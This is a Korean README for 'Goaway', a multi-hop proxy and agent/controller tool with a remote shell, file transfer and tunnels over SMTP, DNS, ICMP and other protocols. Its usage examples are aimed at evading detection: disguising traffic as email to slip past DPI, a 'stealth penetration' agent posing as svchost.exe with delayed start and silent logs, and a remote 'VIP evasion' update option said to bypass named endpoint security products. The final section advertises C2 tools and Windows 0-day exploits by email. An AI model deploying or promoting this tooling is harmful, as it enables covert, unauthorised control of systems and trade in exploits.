# Goaway

> 침투 테스트 및 보안 연구를 위해 깊이 개발된 다중 홉 프록시 도구

[English](README.md) | [中文](README_CN.md) | [Deutsch](README_DE.md) | [Français](README_FR.md) | [日本語](README_JP.md) | **[한국어](README_KO.md)** | [Русский](README_RU.md)

Goaway V2.2은 다중 보안 강화, 프로토콜 위장 향상 및 기능 확장을 거친 심층 커스텀 버전입니다. 기존 아키텍처를 유지하면서 SMTP 트래픽 위장, HMAC-SHA256 사전 인증, HKDF 키 파생, CRC32 메시지 무결성, HTTP 프록시, 자동 업데이트 등의 고급 기능을 추가하여 더 엄격한 트래픽 감사 및 보안 탐지 환경에 적합합니다.

---

---

## 기능

### 원본 기능

- 명령어 자동 완성 및 히스토리가 있는 사용자 친화적 관리 인터페이스
- 명확한 노드 토폴로지 관리
- 풍부한 노드 정보 표시
- 노드 간 능동/수동 연결
- 노드 간 재연결 지원
- SOCKS5/HTTP 프록시를 통한 노드 연결
- SSH 터널을 통한 노드 연결
- 노드 간 트래픽 TCP/WS/SMTP 선택 가능
- UDP/TCP 및 IPv4/IPv6 지원 다중 홉 SOCKS5 프록시
- SSH를 통한 임의 호스트 접근
- 원격 셸
- 파일 업로드/다운로드
- 로컬/원격 포트 매핑
- 포트 재사용
- 필요에 따른 서비스 시작/중지
- 노드 간 상호 인증
- TLS/AES-256-GCM 트래픽 암호화
- 다중 플랫폼 지원 (Linux/Mac/Windows/MIPS/ARM)

### 강화 단계 2

- **SMTP 트래픽 위장**: 노드 간 트래픽이 SMTP 메일 세션으로 표시되어 DPI/트래픽 감사 우회
- **관리 하트비트 간격 조정**: `--heartbeat-interval` 매개변수, 기본 10초
- **에이전트 지연 온라인**: `--delay` 매개변수, 첫 연결 전 0~N초 무작위 대기
- **배너 버전 태그**: V2.2

### 강화 단계 3

- **HMAC-SHA256 사전 인증**: MD5 대체, 타임스탬프 안티 리플레이 도입 (±60초 윈도우)
- **HKDF-SHA256 키 파생**: 제로 패딩 대체, AES 키 공간 강화
- **CRC32 메시지 무결성 검사**: 헤더 체크섬 필드 추가
- **향상된 SMTP 위장**: 다중 행 250 응답, crypto/rand 난수, 이메일 헤더 무작위화, `--smtp-domain`/`--smtp-jitter` 매개변수
- **사용자 정의 WebSocket 경로**: `--ws-path`/`--ws-protocol` 매개변수, 재귀 깊이 제한 (최대 8)
- **YAML 설정 파일 지원**: `--config` 매개변수
- **토큰 버킷 대역폭 제한**: `--bandwidth` 매개변수
- **구조화된 로깅 시스템**: `--log-level`/`--log-file` 매개변수
- **HTTP 프록시 지원**: CONNECT 메서드가 있는 `httpproxy` 명령
- **우아한 종료**: `--grace-timeout` 매개변수
- **파일 전송 MD5 검증**: 업로드/다운로드 시 자동 무결성 검사
- **셸 타임아웃 제어**: `--shell-timeout` 매개변수
- **프로세스 이름 위장**: `--procname` 매개변수
- **사용자 정의 TLS 인증서**: `--cert`/`--key` 매개변수
- **SOCKS5 TCPBind**: 완전한 RFC 1928 구현
- **회피 자동 업데이트**: `--update` 매개변수

### 강화 단계 4

- **Trojan 프로토콜**: TLS/HTTPS 트래픽 특징을 완전히 재사용하여 DPI가 식별 거의 불가, 다중 레이어 방화벽 시나리오에서 최대 침투 능력
- **VMess/VLESS 프로토콜**: TCP/WS 전송, TLS 암호화, 트래픽 위장 및 다중화 지원; 다중 레벨 시나리오에서 균형 잡힌 성능과 은밀성
- **SSH 터널 강화**: ProxyJump/ProxyCommand 다중 홉 캐스케이딩, 양방향 포트 포워딩, SSH over HTTPS, 인증서 인증, ControlMaster 다중화
- **WireGuard 레이어 3 터널**: 경량 고성능, 네이티브 암호화 (ChaCha20-Poly1305), NAT 통과, 다중 레벨 피어 캐스케이딩
- **IPSec (IKEv2) 레이어 3 터널**: 컴플라이언스 등급, AES-256-GCM 강력 암호화, 세밀한 접근 제어, 다중 레벨 터널 중첩, 데드 피어 감지/리키, NAT 통과
- **ICMP 터널**: ICMP만 허용되는 극단적 시나리오; ICMP Echo 패킷으로 프록시 트래픽 캡슐화하여 다중 레벨 침투
- **DNS 터널**: DoH/DoT 암호화 DNS 포워딩 + DNS 패킷 캡슐화로 프록시 트래픽 전송, DNS 하이재킹 및 극단적 시나리오 침투 해결

---

## 빌드

### Makefile 사용

```bash
make              # 모든 플랫폼 빌드
make linux_admin  # Linux admin만 빌드
make linux_agent  # Linux agent만 빌드
make windows_admin # Windows admin만 빌드
make windows_agent # Windows agent만 빌드
```

### 수동 빌드

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## 사용법

### 역할

Goaway은 두 가지 역할이 있습니다:

- `admin` — 운영자가 사용하는 컨트롤러
- `agent` — 대상 호스트에 배포되는 노드

### 용어 정의

- **노드**: `admin` 또는 `agent`
- **능동 모드**: 현재 노드가 다른 노드에 능동적으로 연결
- **수동 모드**: 현재 노드가 특정 포트에서 수신 대기하며 다른 노드의 연결 대기
- **업스트림**: 현재 노드와 부모 노드 간의 트래픽
- **다운스트림**: 현재 노드와 모든 자식 노드 간의 트래픽

### 빠른 시작

```bash
# Admin 수동 수신
./goaway_admin -l 9999 -s 123

# Agent 능동 연결
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## 매개변수 참조

### Admin 매개변수

| 매개변수 | 설명 |
|----------|------|
| `-l` | 수동 모드 수신 주소 `[ip]:<port>` |
| `-s` | 통신 암호화 키, 모든 노드에서 일치해야 함 |
| `-c` | 능동 모드 대상 노드 주소 |
| `--socks5-proxy` | SOCKS5 프록시 주소 |
| `--socks5-proxyu` | SOCKS5 프록시 사용자 이름 |
| `--socks5-proxyp` | SOCKS5 프록시 비밀번호 |
| `--http-proxy` | HTTP 프록시 주소 |
| `--down` | 다운스트림 프로토콜 유형, 기본 raw, 옵션: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable` | TLS 암호화 활성화 |
| `--domain` | TLS SNI / WebSocket 도메인 이름 |
| `--heartbeat` | 하트비트 패킷 활성화 |
| `-smtp` | 다운스트림 SMTP 위장 (`--down smtp`와 동일) |
| `--heartbeat-interval` | 하트비트 간격 (초, 기본: 10, `--heartbeat`와 함께 사용) |
| `--cert` | TLS 인증서 파일 경로 |
| `--key` | TLS 키 파일 경로 |
| `--smtp-domain` | SMTP 위장 도메인 |
| `--smtp-jitter` | SMTP 전송 지터 (ms, 기본: 60) |
| `--ws-path` | WebSocket 업그레이드 경로 (기본: `/api/v1/stream`) |
| `--ws-protocol` | WebSocket 하위 프로토콜 |
| `--config` | YAML 설정 파일 경로 |
| `--bandwidth` | 대역폭 제한 (예: `100KB`, `1MB`) |
| `--log-level` | 로그 레벨: silent/error/warn/info/debug |
| `--log-file` | 로그 파일 경로 |
| `--grace-timeout` | 우아한 종료 타임아웃 (초, 기본: 5) |
| `--update` | VIP 회피 자동 업데이트 활성화 |
| `--trojan-pass` | Trojan 프로토콜 비밀번호 |
| `--trojan-sni` | Trojan TLS SNI 도메인 |
| `--vmess-uuid` | VMess 프로토콜 UUID |
| `--vmess-alterid` | VMess alter ID (기본: 0) |
| `--vmess-security` | VMess 보안: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESS 프로토콜 UUID |
| `--vless-flow` | VLESS 흐름 제어 (예: xtls-rprx-vision) |
| `--ssh-proxyjump` | SSH ProxyJump 체인 (user@host:port,...) |
| `--ssh-over-https` | SSH를 HTTPS 터널로 래핑 |
| `--ssh-cert` | SSH 인증서 파일 경로 |
| `--ssh-mux` | SSH ControlMaster 다중화 활성화 |
| `--wg-privatekey` | WireGuard 개인 키 |
| `--wg-publickey` | WireGuard 피어 공개 키 |
| `--wg-endpoint` | WireGuard 피어 엔드포인트 주소 |
| `--wg-allowedips` | WireGuard 허용 IP (기본: 0.0.0.0/0) |
| `--wg-listenport` | WireGuard 로컬 수신 포트 |
| `--wg-keepalive` | WireGuard 킵얼라이브 간격 (초, 기본: 25) |
| `--ipsec-presharedkey` | IPSec 사전 공유 키 |
| `--ipsec-leftcert` | IPSec 왼쪽 인증서 경로 |
| `--ipsec-rightcert` | IPSec 오른쪽 인증서 경로 |
| `--ipsec-ike` | IPSec IKE 제안 (기본: aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | IPSec ESP 제안 (기본: aes256gcm16-sha2_256) |
| `--icmp-server` | ICMP 터널 서버 주소 |
| `--icmp-size` | ICMP 터널 패킷 크기 (기본: 1024) |
| `--dns-domain` | DNS 터널 도메인 이름 |
| `--dns-doh` | DNS over HTTPS 사용 |
| `--dns-dot` | DNS over TLS 사용 |
| `--dns-upstream` | DNS 업스트림 서버 주소 |

### Agent 매개변수

| 매개변수 | 설명 |
|----------|------|
| `-l` | 수동 모드 수신 주소 `[ip]:<port>` |
| `-s` | 통신 암호화 키 |
| `-c` | 능동 모드 대상 노드 주소 |
| `--socks5-proxy` | SOCKS5 프록시 주소 |
| `--socks5-proxyu` | SOCKS5 프록시 사용자 이름 |
| `--socks5-proxyp` | SOCKS5 프록시 비밀번호 |
| `--http-proxy` | HTTP 프록시 주소 |
| `--reconnect` | 재연결 간격 (초) |
| `--rehost` | 포트 재사용 IP 주소 |
| `--report` | 포트 재사용 포트 번호 |
| `--up` | 업스트림 프로토콜 유형, 기본 raw, 옵션: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--down` | 다운스트림 프로토콜 유형, 기본 raw, 옵션: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs` | 셸 인코딩, 기본 utf-8, 옵션: gbk |
| `--tls-enable` | TLS 암호화 활성화 |
| `--domain` | TLS SNI / WebSocket 도메인 이름 |
| `-smtp` | 업스트림 SMTP 위장 (`--up smtp`와 동일) |
| `--delay` | 첫 연결 전 0~N초 무작위 대기 |
| `--cert` | TLS 인증서 파일 경로 |
| `--key` | TLS 키 파일 경로 |
| `--smtp-domain` | SMTP 위장 도메인 |
| `--smtp-jitter` | SMTP 전송 지터 (ms, 기본: 60) |
| `--ws-path` | WebSocket 업그레이드 경로 (기본: `/api/v1/stream`) |
| `--ws-protocol` | WebSocket 하위 프로토콜 |
| `--config` | YAML 설정 파일 경로 |
| `--bandwidth` | 대역폭 제한 (예: `100KB`, `1MB`) |
| `--log-level` | 로그 레벨: silent/error/warn/info/debug |
| `--log-file` | 로그 파일 경로 |
| `--grace-timeout` | 우아한 종료 타임아웃 (초, 기본: 5) |
| `--shell-timeout` | 셸 명령 타임아웃 (초, 0=무제한) |
| `--procname` | 프로세스 이름 위장 |
| `--update` | VIP 회피 자동 업데이트 활성화 |
| `--trojan-pass` | Trojan 프로토콜 비밀번호 |
| `--trojan-sni` | Trojan TLS SNI 도메인 |
| `--vmess-uuid` | VMess 프로토콜 UUID |
| `--vmess-alterid` | VMess alter ID (기본: 0) |
| `--vmess-security` | VMess 보안: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESS 프로토콜 UUID |
| `--vless-flow` | VLESS 흐름 제어 (예: xtls-rprx-vision) |
| `--ssh-proxyjump` | SSH ProxyJump 체인 (user@host:port,...) |
| `--ssh-over-https` | SSH를 HTTPS 터널로 래핑 |
| `--ssh-cert` | SSH 인증서 파일 경로 |
| `--ssh-mux` | SSH ControlMaster 다중화 활성화 |
| `--wg-privatekey` | WireGuard 개인 키 |
| `--wg-publickey` | WireGuard 피어 공개 키 |
| `--wg-endpoint` | WireGuard 피어 엔드포인트 주소 |
| `--wg-allowedips` | WireGuard 허용 IP (기본: 0.0.0.0/0) |
| `--wg-listenport` | WireGuard 로컬 수신 포트 |
| `--wg-keepalive` | WireGuard 킵얼라이브 간격 (초, 기본: 25) |
| `--ipsec-presharedkey` | IPSec 사전 공유 키 |
| `--ipsec-leftcert` | IPSec 왼쪽 인증서 경로 |
| `--ipsec-rightcert` | IPSec 오른쪽 인증서 경로 |
| `--ipsec-ike` | IPSec IKE 제안 (기본: aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | IPSec ESP 제안 (기본: aes256gcm16-sha2_256) |
| `--icmp-server` | ICMP 터널 서버 주소 |
| `--icmp-size` | ICMP 터널 패킷 크기 (기본: 1024) |
| `--dns-domain` | DNS 터널 도메인 이름 |
| `--dns-doh` | DNS over HTTPS 사용 |
| `--dns-dot` | DNS over TLS 사용 |
| `--dns-upstream` | DNS 업스트림 서버 주소 |

---

## SMTP 트래픽 위장

### 작동 원리

노드 간 TCP 트래픽이 네트워크에서 SMTP 메일 세션으로 표시되어 DPI, 트래픽 감사 또는 보안 장비를 "정상적인 이메일 활동"으로 통과할 가능성이 높습니다.

| 단계 | 설명 |
|------|------|
| 핸드셰이크 | 서버가 `220 ... ESMTP` 전송, 클라이언트가 `EHLO <random>` 전송, 서버가 다중 행 `250-XXX` 응답 |
| 각 메시지 | `MAIL FROM` / `RCPT TO` / `DATA`, 본문에 무작위 Subject + base64(payload), `\r\n.\r\n`으로 종료 |
| 타이밍 | 전송 전 0~Nms 무작위 지연 (`--smtp-jitter`), 타이밍 패턴 파괴 |

### 사용 시 주의사항

Admin과 Agent **모두 SMTP를 사용해야 합니다** (한쪽만 SMTP, 다른 쪽은 raw 혼용 불가).

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### SMTP 강화 매개변수

```bash
# 사용자 정의 이메일 도메인
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# 사용자 정의 전송 지터 범위
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**YAML 설정**: `config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## VIP 자동 회피 업데이트

`--update` 매개변수를 활성화하면 VIP 회피 버전 업데이트 서버에 실시간으로 연결됩니다. Falcon, FireEye, Trend Micro, Kaspersky 등 보안 소프트웨어의 탐지를 우회할 수 있습니다.

```bash
# 기본 업데이트 서버 사용
./goaway_agent --update

./goaway_admin --update
```

---

## 보안 기능

### Trojan 프로토콜

TLS/HTTPS 트래픽 특징을 완전히 재사용하여 DPI가 식별 거의 불가합니다. Trojan은 SHA224 비밀번호 해시로 인증하며 트래픽은 표준 HTTPS로 표시됩니다.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**YAML 설정**: `config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### VMess/VLESS 프로토콜

VMess는 AES-128-GCM/Chacha20-Poly1305 암호화를 지원합니다. VLESS는 외부 TLS 암호화에 의존하여 가볍고 효율적입니다.

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**YAML 설정**: `config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### SSH 터널 강화

ProxyJump 다중 홉 캐스케이딩, SSH over HTTPS, 인증서 인증 및 ControlMaster 다중화를 지원합니다.

```bash
# ProxyJump 다중 홉 캐스케이딩
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# 인증서 인증 + 다중화
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**YAML 설정**: `config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### WireGuard 레이어 3 터널

경량 고성능, 네이티브 ChaCha20-Poly1305 암호화, 강력한 NAT 통과 능력.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**YAML 설정**: `config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### IPSec (IKEv2) 레이어 3 터널

컴플라이언스 시나리오에 필요, AES-256-GCM 강력 암호화, 데드 피어 감지/리키 및 NAT 통과를 지원합니다.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**YAML 설정**: `config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### ICMP 터널

ICMP만 허용되는 극단적 시나리오; ICMP Echo 패킷으로 프록시 트래픽 캡슐화.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**YAML 설정**: `config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### DNS 터널

DoH/DoT 암호화 DNS 포워딩 및 DNS 패킷 캡슐화로 프록시 트래픽 전송을 지원합니다.

```bash
# DNS 터널
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# DoH 암호화 DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# DoT 암호화 DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**YAML 설정**: `config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### HMAC-SHA256 사전 인증

원래 MD5 인증을 HMAC-SHA256으로 대체하여 32바이트 인증 토큰을 생성하고, 안티 리플레이 보호를 위해 8바이트 타임스탬프를 도입합니다 (±60초 윈도우).

### HKDF-SHA256 키 파생

AES 키 파생이 제로 패딩에서 HKDF-SHA256으로 업그레이드되어, `goaway-aes-key`를 솔트로, `V2.2`를 info 매개변수로 사용하여 키 공간을 크게 강화합니다.

### CRC32 메시지 무결성

메시지 헤더에 체크섬 필드가 포함되어, `ConstructData` 시 계산되고 `DeconstructData` 시 검증되어 메시지 무결성을 보장합니다.

### 사용자 정의 TLS 인증서

동적으로 생성된 인증서 대신 사용자 정의 TLS 인증서를 지원하여 은밀성 향상:

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**YAML 설정**: `config/smtp_tls.yaml` (TLS 설정 예제 포함)

---

## 포트 재사용

### SO_REUSEPORT/SO_REUSEADDR 모드

주로 Windows와 macOS를 지원합니다. Linux도 작동하지만 더 많은 제한이 있습니다.

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**YAML 설정**: `config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### IPTABLES 모드

Linux 전용, root 권한 필요.

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# 포트 재사용 규칙 활성화
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# 포트 재사용 규칙 비활성화
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## 다중 레벨 네트워크 구축

```bash
# 1단계: Admin 수신
./goaway_admin -l 9999 -s 123

# 2단계: Agent-1이 Admin에 연결
./goaway_agent -c 127.0.0.1:9999 -s 123

# 3단계: Agent-2가 수동으로 수신
./goaway_agent -l 10000 -s 123

# 4단계: Admin 콘솔에서 Agent-2를 네트워크에 추가
# 입력: use 0 -> connect <agent2_ip>:10000

# 5단계: 또는 Agent-1이 새 포트에서 수신
# 입력: use 0 -> listen -> 1.Normal Passive 선택 -> 10001 입력

# 6단계: Agent-3이 Agent-1에 연결
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## 완전한 사용 예제

### SMTP + TLS + 하트비트

```bash
# Admin (1592에서 수신, 키 123, SMTP + TLS + 하트비트)
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent (192.168.1.100:1592에 연결, 연결 전 0~120초 지연)
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + 사용자 정의 경로 + 대역폭 제한

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**YAML 설정**: `config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### 은밀한 침투 설정

```bash
# 프로세스 위장 + 지연 온라인 + 조용한 로깅
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**YAML 설정**: `config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### 프록시 체인 설정

```bash
# SOCKS5 프록시를 통한 연결
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**YAML 설정**: `config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### 다중 레벨 네트워크 설정

**YAML 설정**: `config/multi_hop.yaml` / `config/basic.yaml`

```bash
# 기본 설정으로 Admin
./goaway_admin --config config/basic.yaml

# 다중 홉 설정으로 Agent
./goaway_agent --config config/multi_hop.yaml
```

### YAML 설정 파일 개요

모든 설정 파일은 `config/` 디렉토리에 있으며, `--config` 매개변수로 로드합니다:

| 설정 파일 | 설명 | 역할 |
|-----------|------|------|
| `config/basic.yaml` | 기본 Admin/Agent 설정 | Admin |
| `config/smtp_tls.yaml` | SMTP + TLS + 하트비트 설정 | Admin/Agent |
| `config/websocket.yaml` | WebSocket 사용자 정의 경로 + 대역폭 제한 | Admin/Agent |
| `config/trojan.yaml` | Trojan 프로토콜 설정 | Admin/Agent |
| `config/vmess.yaml` | VMess 프로토콜 설정 | Agent |
| `config/vless.yaml` | VLESS 프로토콜 설정 | Agent |
| `config/ssh_tunnel.yaml` | SSH 터널 설정 | Agent |
| `config/wireguard.yaml` | WireGuard 레이어 3 터널 설정 | Admin/Agent |
| `config/ipsec.yaml` | IPSec (IKEv2) 터널 설정 | Admin/Agent |
| `config/icmp.yaml` | ICMP 터널 설정 | Admin/Agent |
| `config/dns.yaml` | DNS 터널 설정 (DoH/DoT 포함) | Agent |
| `config/multi_hop.yaml` | 다중 홉 혼합 프로토콜 설정 | Admin/Agent |
| `config/stealth.yaml` | 은밀 침투 설정 (프로세스 위장 + 지연 + 조용한 모드) | Agent |
| `config/port_reuse.yaml` | 포트 재사용 설정 | Agent |
| `config/proxy_chain.yaml` | SOCKS5/HTTP 프록시 체인 설정 | Agent |

```yaml
# config/basic.yaml 예제
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## 명령 참조

### 메인 패널 명령

| 명령 | 설명 |
|------|------|
| `help` | 도움말 정보 표시 |
| `detail` | 연결된 노드 세부 정보 표시 |
| `topo` | 노드 토폴로지 표시 |
| `use <id>` | 대상 노드 선택 |
| `exit` | Goaway 종료 |

### 노드 패널 명령

| 명령 | 설명 |
|------|------|
| `help` | 도움말 정보 표시 |
| `status` | 노드 상태 표시 (socks/forward/backward) |
| `listen` | 현재 노드에서 포트 수신 시작 |
| `addmemo <string>` | 현재 노드에 메모 추가 |
| `delmemo` | 현재 노드 메모 삭제 |
| `ssh <ip:port>` | 현재 노드를 통해 SSH 시작 |
| `shell` | 현재 노드에서 대화형 셸 시작 |
| `socks <lport> [user] [pass]` | SOCKS5 서버 시작 |
| `stopsocks` | SOCKS5 서비스 종료 |
| `httpproxy <lport>` | HTTP 프록시 시작 |
| `connect <ip:port>` | 새 노드에 연결 |
| `sshtunnel <ip:sshport> <agent port>` | SSH 터널로 토폴로지에 노드 추가 |
| `upload <local> <remote>` | 현재 노드에 파일 업로드 |
| `download <remote> <local>` | 현재 노드에서 파일 다운로드 |
| `forward <lport> <ip:port>` | 로컬 포트를 특정 원격 ip:port로 포워딩 |
| `stopforward` | 포워드 서비스 종료 |
| `backward <rport> <lport>` | 원격 포트(agent)를 로컬 포트(admin)로 역방향 포워딩 |
| `stopbackward` | 역방향 포워드 서비스 종료 |
| `shutdown` | 현재 노드 종료 |
| `back` | 상위 패널로 돌아가기 |
| `exit` | Goaway 종료 |

---

## 재연결 메커니즘

- `--reconnect` 없이 능동 모드로 시작된 노드는 부모 노드가 오프라인되면 능동적으로 연결 해제됩니다
- `--reconnect`가 설정된 노드는 지정된 간격으로 재연결을 시도합니다
- 수동 모드로 시작된 노드는 능동적으로 연결 해제하지 않고 지정된 포트에서 재수신합니다
- 재연결 시 항상 누락된 브랜치의 **헤드 노드**에 연결하십시오

---

## 중요 참고사항

1. **TLS 일관성**: Admin과 Agent는 모두 `--tls-enable`을 활성화하거나 비활성화해야 합니다
2. **SMTP 일관성**: 양쪽 모두 SMTP 또는 raw를 일관되게 선택해야 합니다; 혼용은 허용되지 않습니다
3. **도메인 이름**: Agent의 `--domain`은 Admin의 IP 또는 도메인 이름이어야 합니다 (TLS SNI용)
4. **IPTABLES 정리**: `kill -9`는 iptables 규칙을 자동으로 정리할 수 없습니다; 수동으로 `reuse.py --stop`을 실행하십시오
5. **노드 오프라인**: 노드가 오프라인되면 관련된 모든 socks/forward/backward 서비스가 강제로 중지됩니다
6. **파일 검증**: 업로드/다운로드 파일은 MD5 무결성 검사로 자동 검증됩니다
7. **프로세스 위장**: `--procname`으로 표시되는 프로세스 이름을 수정하여 은밀성을 향상할 수 있습니다

---

## 기술 아키텍처

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│  (컨트롤러)  │         │   (노드)    │         │ (자식 노드)  │
└─────────────┘         └─────────────┘         └─────────────┘
```

### 핵심 모듈

| 모듈 | 경로 | 설명 |
|------|------|------|
| AES-256-GCM 암호화 | `crypto/aes.go` | HKDF-SHA256 키 파생 + AES-GCM 암호화/복호화 |
| Gzip 압축 | `crypto/gzip.go` | 데이터 압축/해제 |
| 사전 인증 | `share/preauth.go` | HMAC-SHA256 + 타임스탬프 안티 리플레이 |
| 통신 프로토콜 | `protocol/` | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| SOCKS5 프록시 | `admin/handler/socks.go` + `agent/handler/socks.go` | 완전한 RFC 1928 구현 |
| HTTP 프록시 | `admin/handler/httpproxy.go` | CONNECT 메서드 지원 |
| 토폴로지 관리 | `admin/topology/topology.go` | 트리 기반 노드 토폴로지 |
| 포트 재사용 | `agent/initial/method.go` | SO_REUSEPORT + IPTABLES |
| VIP 회피 업데이트 | `share/updater.go` | VIP 회피 업데이트 확인 |
| 설정 | `share/config.go` | YAML 설정 파싱 |
| 로깅 | `share/logger.go` | 구조화된 로깅 |
| 대역폭 제어 | `share/ratelimit.go` | 토큰 버킷 속도 제한 |
| 프로세스 위장 | `share/stealth.go` | 프로세스 이름 수정 |

---

# VIP 자동 회피 업데이트 활성화 방법

`--update` 매개변수를 활성화하면 VIP 회피 버전 업데이트 서버에 실시간으로 연결됩니다. Falcon, FireEye, Trend Micro, Kaspersky 등 보안 소프트웨어의 탐지를 우회할 수 있습니다.

- 새로운 기능 요청은 `RutgerFlohil1@gmail.com`으로 연락하십시오
- VIP 회피 업데이트 접근을 활성화하려면 `RutgerFlohil1@gmail.com`으로 연락하십시오
- C2 도구, Windows 0day 익스플로잇은 `RutgerFlohil1@gmail.com`으로 연락하십시오
